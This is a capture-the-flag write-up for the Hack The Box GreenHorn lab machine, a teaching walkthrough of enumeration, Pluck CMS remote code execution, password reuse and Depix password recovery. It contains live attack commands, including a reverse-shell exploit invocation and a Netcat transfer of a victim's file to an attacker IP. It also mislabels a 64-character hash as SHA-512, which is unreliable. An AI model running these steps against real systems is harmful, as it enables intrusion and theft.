# Hack The Box – GreenHorn Write-up
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** GreenHorn  
**Difficulty:** Easy  
**Operating System:** Linux  
**Target IP:** 10.10.11.25  
**Attacker IP:** 10.10.14.25

## 1. Introduction

This write-up covers the complete exploitation process of the GreenHorn machine from Hack The Box, starting with initial reconnaissance and ending with root access.

The machine exposes SSH, HTTP, and a Gitea instance. During enumeration, I discovered a password hash inside a publicly accessible repository. After recovering the password, I used it to access the Pluck CMS administration panel.

The outdated Pluck CMS installation allowed remote code execution through its module installation functionality, providing an initial shell as `www-data`.

Further investigation revealed that the same password could be used to access the local account `junior`. A PDF document in the user's home directory contained a pixelated password. By extracting the image and processing it with Depix, I recovered the hidden password and used it to obtain root access through SSH.

## 2. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port and service enumeration |
| Gobuster | Directory and endpoint discovery |
| Curl | HTTP request inspection |
| CrackStation | SHA-512 hash lookup |
| Netcat | Reverse shell and file transfer |
| Pluck CMS exploit | Initial remote code execution |
| pdfimages | Extracting images from PDF |
| Depix | Recovering pixelated text |
| SSH | Remote authentication |

---

# 3. Initial Reconnaissance

## 3.1. Port Scanning with Nmap

I started by performing a full TCP port scan to identify the services exposed by the target.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ sudo nmap -sS -sC -sV -Pn -p- -T4 -A -oN greenhorn_scan.txt 10.10.11.25
```

The scan identified three open ports.

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
3000/tcp open  http    Gitea
```

### Scan Results

| Port | Service | Information |
|---|---|---|
| 22 | SSH | OpenSSH 8.9p1 |
| 80 | HTTP | Nginx 1.18.0 |
| 3000 | HTTP | Gitea |

Port 80 appeared to host a web application, while port 3000 exposed a Gitea interface.

I decided to investigate both web services before attempting authentication.

---

# 4. Web Enumeration

## 4.1. Inspecting the Main Website

I first sent an HTTP request directly to the target IP using Curl.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ curl -v http://10.10.11.25
```

The server responded with:

```text
HTTP/1.1 302 Moved Temporarily
Server: nginx/1.18.0 (Ubuntu)
Location: http://greenhorn.htb/
```

The response indicated that the web server expected requests to use the hostname `greenhorn.htb`.

I therefore added the hostname to my local hosts file.

```bash
iamwhoiam@stp369:~$ echo "10.10.11.25 greenhorn.htb" | sudo tee -a /etc/hosts
```

After configuring DNS resolution locally, I accessed:

```text
http://greenhorn.htb/
```

## 4.2. Directory Enumeration with Gobuster

To identify additional directories and potentially interesting files, I used Gobuster.

```bash
iamwhoiam@stp369:~$ gobuster dir -u http://greenhorn.htb/ -w /usr/share/dirb/wordlists/big.txt -b 302
```

The scan returned several interesting paths.

```text
/data          (Status: 301)
/docs          (Status: 301)
/files         (Status: 301)
/images        (Status: 301)
/robots.txt    (Status: 200)
```

I investigated the discovered directories individually.

### Checking /images/

```bash
iamwhoiam@stp369:~$ curl -i http://greenhorn.htb/images/
```

The server returned:

```text
HTTP/1.1 403 Forbidden
Server: nginx/1.18.0 (Ubuntu)
```

This indicated that direct access to the directory was restricted.

### Checking /data/

```bash
iamwhoiam@stp369:~$ curl -i http://greenhorn.htb/data/
```

This endpoint returned an HTML response containing a redirect:

```html
<meta http-equiv="refresh" content="0; url=../">
```

Although these directories did not immediately reveal useful information, the enumeration helped map the available web content.

## 4.3. Enumerating Port 3000

Next, I focused on the second web service running on port 3000.

```bash
iamwhoiam@stp369:~$ gobuster dir -u http://greenhorn.htb:3000/ -w /usr/share/dirb/wordlists/big.txt
```

The results included:

```text
/admin          (Status: 303)
/explore        (Status: 303)
/issues         (Status: 303)
/milestones     (Status: 303)
/notifications  (Status: 303)
/v2             (Status: 401)
```

The `/explore` endpoint was particularly interesting because it could potentially expose publicly available repositories.

I opened the Gitea interface and started examining the accessible repositories.

---

# 5. Discovering Credentials in Gitea

## 5.1. Repository Enumeration

While browsing the Gitea instance, I discovered a repository belonging to `GreenAdmin`.

Inside the repository, I navigated to:

```text
/GreenAdmin/GreenHorn/src/branch/main/data/settings/pass.php
```

The file contained a password hash.

This was an important finding because the hash appeared to be associated with the authentication mechanism of the web application.

## 5.2. Recovering the Password

I copied the discovered hash and submitted it to CrackStation for identification and recovery.

The recovered information was:

```text
Hash:
d5443aef1b64544f3685bf112f6c405218c573c7279a831b1fe9612e3a4d7704

Algorithm:
SHA-512

Recovered password:
iloveyou1
```

With the password recovered, I moved on to investigate the main application's login functionality.

## 5.3. Accessing Pluck CMS

The login interface was available at:

```text
http://greenhorn.htb/login.php
```

I used the recovered password to authenticate.

Further investigation identified the CMS as Pluck CMS version 4.7.18.

This version was vulnerable to remote code execution through its module installation functionality.

---

# 6. Initial Access – Pluck CMS RCE

## 6.1. Preparing a Reverse Shell Listener

Before executing the exploit, I opened a Netcat listener on port 9443.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ nc -lvnp 9443
```

The listener was ready to receive an incoming connection.

## 6.2. Downloading the Exploit

I obtained the public Pluck CMS 4.7.18 RCE exploit and downloaded the repository.

```bash
iamwhoiam@stp369:~$ git clone https://github.com/b0ySie7e/Pluck_Cms_4.7.18_RCE_Exploit
```

After downloading the files, I entered the exploit directory.

```bash
iamwhoiam@stp369:~$ cd Pluck_Cms_4.7.18_RCE_Exploit
```

## 6.3. Executing the Exploit

I supplied the recovered password, attacker VPN address, listener port, and target URL.

```bash
iamwhoiam@stp369:~/Pluck_Cms_4.7.18_RCE_Exploit$ python3 exploit_pluckv4.7.18_RCE.py --password iloveyou1 --ip 10.10.14.25 --port 9443 --host http://greenhorn.htb/
```

The exploit successfully created and uploaded the malicious module.

```text
[+] Creating payload
[+] Overwriting .php file
[+] Creating ZIP file
Login successful
[+] ZIP file uploaded successfully
```

## 6.4. Receiving the Reverse Shell

Shortly after the exploit completed, my Netcat listener received a connection from the target.

**Attacker Machine:**

```text
iamwhoiam@stp369:~$ nc -lvnp 9443

Ncat: Listening on :::9443
Ncat: Listening on 0.0.0.0:9443
Ncat: Connection from 10.10.11.25.
```

The reverse shell was established under the `www-data` account.

**Target Machine:**

```bash
www-data@greenhorn:~/html/pluck/data/modules$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Initial access was successful, but `www-data` did not have permission to access all the information required for further exploitation.

---

# 7. Privilege Escalation to Junior

## 7.1. Inspecting the Home Directory

I began exploring the home directories to identify other users and potentially accessible files.

```bash
www-data@greenhorn:~$ ls -la /home/
```

The machine contained a user named `junior`.

I inspected the contents of that user's home directory.

```bash
www-data@greenhorn:~$ ls -la /home/junior/
```

The directory contained two interesting files:

```text
Using OpenVAS.pdf
user.txt
```

However, attempting to read the user flag directly resulted in a permission error.

```bash
www-data@greenhorn:~$ cat /home/junior/user.txt
cat: /home/junior/user.txt: Permission denied
```

This confirmed that I needed to obtain access as `junior`.

## 7.2. Switching to Junior

Since I had already recovered the password `iloveyou1`, I tested whether it could also authenticate the local `junior` account.

```bash
www-data@greenhorn:~$ su - junior
Password: 
```

Authentication succeeded.

I verified the current user:

```bash
junior@greenhorn:~$ whoami
junior
```

I could now access the previously restricted home directory.

## 7.3. Retrieving the User Flag

I read the user flag:

```bash
junior@greenhorn:~$ cat user.txt
```

The flag was successfully retrieved.

---

# 8. Extracting the PDF for Further Analysis

## 8.1. Identifying the Interesting PDF

While examining the contents of `/home/junior`, I noticed the file:

```text
Using OpenVAS.pdf
```

I decided to inspect the document because it could contain useful information for the next privilege escalation stage.

Since the PDF was located on the compromised machine, I transferred it to my attacker system using Netcat.

## 8.2. Preparing the Receiving Listener

On my attacker machine, I opened a listener on port 8080 and redirected incoming data into a local PDF file.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ nc -lvnp 8080 > Using_OpenVAS.pdf
```

The listener was now waiting for the file transfer.

## 8.3. Sending the PDF from the Target

In the SSH session as `junior`, I used Netcat to transfer the PDF.

**Target Machine:**

```bash
junior@greenhorn:~$ nc 10.10.14.25 8080 < "Using OpenVAS.pdf"
```

After the transfer completed, the document was available locally on my attacker machine.

---

# 9. Recovering the Pixelated Password Using Depix

## 9.1. Examining the PDF

After opening the downloaded PDF, I noticed that it contained a password that had been pixelated.

Instead of treating this as ordinary redacted text, I investigated whether the pixelation technique could be reversed.

During my research, I came across Depix, a tool designed to recover certain types of pixelated text by matching image blocks against a reference image.

## 9.2. Installing Depix

I downloaded the Depix repository.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ git clone https://github.com/spipm/Depix
```

Then I entered the project directory.

```bash
iamwhoiam@stp369:~$ cd Depix
```

## 9.3. Extracting Images from the PDF

Before using Depix, I needed to extract the embedded image from the PDF.

I used `pdfimages` to extract the image into a PPM file.

```bash
iamwhoiam@stp369:~$ pdfimages ~/Using_OpenVAS.pdf password
```

The extraction generated an image file similar to:

```text
password-000.ppm
```

I moved the extracted image into the Depix project directory.

```bash
iamwhoiam@stp369:~$ mv ~/password-000.ppm ~/Depix/
```

## 9.4. Processing the Pixelated Image

Depix requires a reference image that resembles the original text rendering environment.

The project includes a sample Windows Notepad reference image that can be used for this purpose.

I executed the following command:

```bash
iamwhoiam@stp369:~/Depix$ python3 depix.py \
-p password-000.ppm \
-s images/searchimages/debruinseq_notepad_Windows10_closeAndSpaced.png \
-o recovered_password.png
```

The tool analyzed the pixel blocks and attempted to reconstruct the original characters.

After processing, it generated:

```text
recovered_password.png
```

## 9.5. Recovered Password

Inspecting the generated image revealed the following text:

```text
sidefromsidetheothersidesidefromsidetheotherside
```

This appeared to be the password needed for the final privilege escalation stage.

---

# 10. Root Privilege Escalation

## 10.1. Testing Sudo Permissions

Before attempting another authentication method, I checked whether `junior` had any useful sudo permissions.

```bash
junior@greenhorn:~$ sudo -l
```

The attempt to execute privileged commands did not provide a useful escalation path.

I then tested whether the recovered password could be used directly with the root SSH service.

## 10.2. Accessing Root Through SSH

Since SSH was already exposed on port 22, I attempted to authenticate as root using the recovered password.

From my attacker machine:

```bash
iamwhoiam@stp369:~$ ssh root@greenhorn.htb
```

After entering the recovered password, authentication succeeded.

I verified the account:

```bash
root@greenhorn:~# id
uid=0(root) gid=0(root) groups=0(root)
```

I had successfully obtained root access to the GreenHorn machine.

## 10.3. Retrieving the Root Flag

Finally, I navigated to the root directory and read the flag.

```bash
root@greenhorn:~# cat /root/root.txt
```
![](images/2.png)

The root flag was successfully retrieved.

---

# 11. Conclusion

GreenHorn demonstrates how seemingly minor security weaknesses can be combined to compromise an entire Linux machine.

The exploitation process involved several important stages:

1. **Reconnaissance:** Nmap identified SSH, HTTP, and Gitea services.
2. **Credential Discovery:** A password hash was discovered inside a publicly accessible Gitea repository.
3. **Initial Access:** The recovered password provided access to Pluck CMS, where a vulnerable module installation feature enabled remote code execution.
4. **User Privilege Escalation:** Password reuse allowed switching from `www-data` to `junior`.
5. **Information Recovery:** A pixelated password inside a PDF was recovered using Depix.
6. **Root Access:** The recovered password was reused for root SSH authentication.

The key security lessons from this machine include avoiding password reuse, protecting sensitive information stored in public repositories, keeping CMS software updated, and never relying on pixelation as a secure method of concealing passwords.

Overall, GreenHorn was an interesting machine that combined web enumeration, credential discovery, CMS exploitation, file analysis, and Linux privilege escalation into a single attack chain.
